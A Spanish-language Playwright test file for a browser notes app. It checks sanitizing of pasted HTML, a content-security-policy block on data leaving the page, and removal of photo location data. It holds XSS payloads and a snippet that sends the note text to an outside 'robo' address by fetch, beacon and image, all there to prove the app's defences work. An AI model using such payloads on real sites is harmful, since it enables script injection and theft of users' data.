"""Seguridad: lo que entra de fuera llega limpio, y lo escrito no sale."""
import base64
import hashlib
import re

from playwright.sync_api import expect

from conftest import RAIZ

MALICIOSO = """
<h1 onclick="window.entro = 1" style="color:red">Oferta</h1>
<script>window.entro = 1</script>
<img src="x" onerror="window.entro = 1">
<a href="javascript:window.entro = 1">clic</a>
<iframe src="https://ejemplo.com"></iframe>
<p>texto normal</p>
"""


def test_pegar_algo_malicioso_no_ejecuta_nada(notas):
    notas.pegar(MALICIOSO, "Oferta")
    notas.pagina.wait_for_timeout(200)
    assert notas.pagina.evaluate("window.entro") is None
    html = notas.html()
    for peligro in ("onclick", "onerror", "<script", "<iframe", "javascript:", "color:red"):
        assert peligro not in html
    assert "texto normal" in html


def test_pegar_en_un_titulo_no_deja_estilos_escondidos(notas):
    notas.escribir("# Lista ")
    notas.pegar("<p>del <b>mercado</b></p>", "del mercado")
    assert notas.texto().strip() == "Lista del mercado"
    assert "style=" not in notas.html()


def test_arrastrar_texto_de_otra_pagina_llega_limpio(notas):
    notas.escribir("nota")
    notas.soltar(
        '<p style="font-family:Impact;color:red;font-size:40px" class="ajena">arrastrado</p>',
        "arrastrado",
    )
    html = notas.html()
    assert "arrastrado" in html
    assert "style=" not in html
    assert "ajena" not in html


def test_las_notas_no_pueden_salir_a_otro_sitio(notas, de_fuera):
    """Aunque se colara un código ajeno, la página misma le cierra la puerta."""
    notas.escribir("mi secreto")
    notas.pagina.evaluate(
        """async (fuera) => {
          const robo = fuera + '/robo?' + encodeURIComponent(document.getElementById('editor').textContent);
          await fetch(robo, { mode: 'no-cors' }).catch(() => {});
          navigator.sendBeacon(robo);
          new Image().src = robo;
        }""",
        de_fuera.direccion,
    )
    notas.pagina.wait_for_timeout(400)
    assert de_fuera.pedidos == []

def test_la_firma_del_codigo_esta_al_dia():
    """La página solo ejecuta el código que tiene esta firma. Al cambiarlo, hay que renovarla."""
    pagina = (RAIZ / "index.html").read_text(encoding="utf-8")
    codigo = re.search(r"<script>(.*?)</script>", pagina, re.S).group(1)
    firma = base64.b64encode(hashlib.sha256(codigo.encode("utf-8")).digest()).decode()
    assert f"script-src 'sha256-{firma}'" in pagina, f"La firma nueva es sha256-{firma}"

PEGAR_FOTO = """async (e, [html, texto]) => {
  const lienzo = document.createElement('canvas');
  lienzo.width = lienzo.height = 8;
  const foto = new Uint8Array(await (await new Promise((ok) => lienzo.toBlob(ok, 'image/jpeg'))).arrayBuffer());
  // Un bloque EXIF, como el que ponen los celulares con el lugar de la foto.
  const lugar = new TextEncoder().encode('Exif\\0\\0LUGAR-DE-LA-FOTO');
  const bloque = new Uint8Array([0xff, 0xe1, 0, lugar.length + 2, ...lugar]);
  const archivo = new File([foto.slice(0, 2), bloque, foto.slice(2)], 'foto.jpg', { type: 'image/jpeg' });
  const datos = new DataTransfer();
  datos.items.add(archivo);
  if (html) { datos.setData('text/html', html); datos.setData('text/plain', texto); }
  e.dispatchEvent(new ClipboardEvent('paste', { clipboardData: datos, bubbles: true, cancelable: true }));
}"""


def test_una_foto_pequena_entra_sin_el_lugar_donde_se_tomo(notas):
    notas.editor.evaluate(PEGAR_FOTO, ["", ""])
    foto = notas.editor.locator("img").get_attribute("src")
    assert b"LUGAR" not in base64.b64decode(foto.split(",")[1])


def test_una_imagen_que_trae_su_direccion_tambien_entra(notas):
    notas.editor.evaluate(PEGAR_FOTO, ['<img src="https://ejemplo.com/foto.jpg">', "https://ejemplo.com/foto.jpg"])
    expect(notas.editor.locator("img")).to_have_count(1)
    assert "ejemplo.com" not in notas.html()


def test_un_formulario_tramposo_no_rompe_el_pegado(notas):
    notas.pegar('<form><input name="tagName"><img name="childNodes"><p>texto util</p></form>', "texto util")
    assert "texto util" in notas.texto()


def test_la_copia_de_la_carpeta_tampoco_puede_pedir_nada(contexto, abrir):
    contexto.add_init_script("window.showDirectoryPicker = () => navigator.storage.getDirectory()")
    notas = abrir()
    notas.escribir("copia")
    notas.pagina.locator("#btn-carpeta").click()
    expect(notas.pagina.locator("#estado")).to_have_text(re.compile("^Guardado"))
    copia = notas.pagina.evaluate("""async () => {
      const dir = await (await navigator.storage.getDirectory()).getDirectoryHandle('notas');
      for await (const m of dir.values()) return (await m.getFile()).text();
    }""")
    assert "default-src 'none'" in copia
    assert "script-src" not in copia


def test_una_foto_dentro_de_lo_pegado_entra_liviana_y_sin_el_lugar(notas):
    """Lo copiado de una página puede traer la foto metida en el texto, con su tamaño y su ubicación."""
    foto = notas.pagina.evaluate(
        """() => {
          const lienzo = document.createElement('canvas');
          lienzo.width = 2400; lienzo.height = 20;
          const [, datos] = lienzo.toDataURL('image/jpeg').split(',');
          const lugar = 'Exif\\0\\0LUGAR-DE-LA-FOTO', b = atob(datos);
          return btoa(b.slice(0, 2) + '\\xff\\xe1\\0' + String.fromCharCode(lugar.length + 2) + lugar + b.slice(2));
        }"""
    )
    assert b"LUGAR-DE-LA-FOTO" in base64.b64decode(foto)
    notas.pegar(f'<p>La playa</p><img src="data:image/jpeg;base64,{foto}">', "La playa")
    imagen = notas.editor.locator("img")
    expect(imagen).to_be_visible()
    assert b"LUGAR-DE-LA-FOTO" not in base64.b64decode(imagen.get_attribute("src").split(",")[1])
    assert imagen.evaluate("async (i) => { await i.decode(); return i.naturalWidth; }") <= 1600
    assert "La playa" in notas.texto()
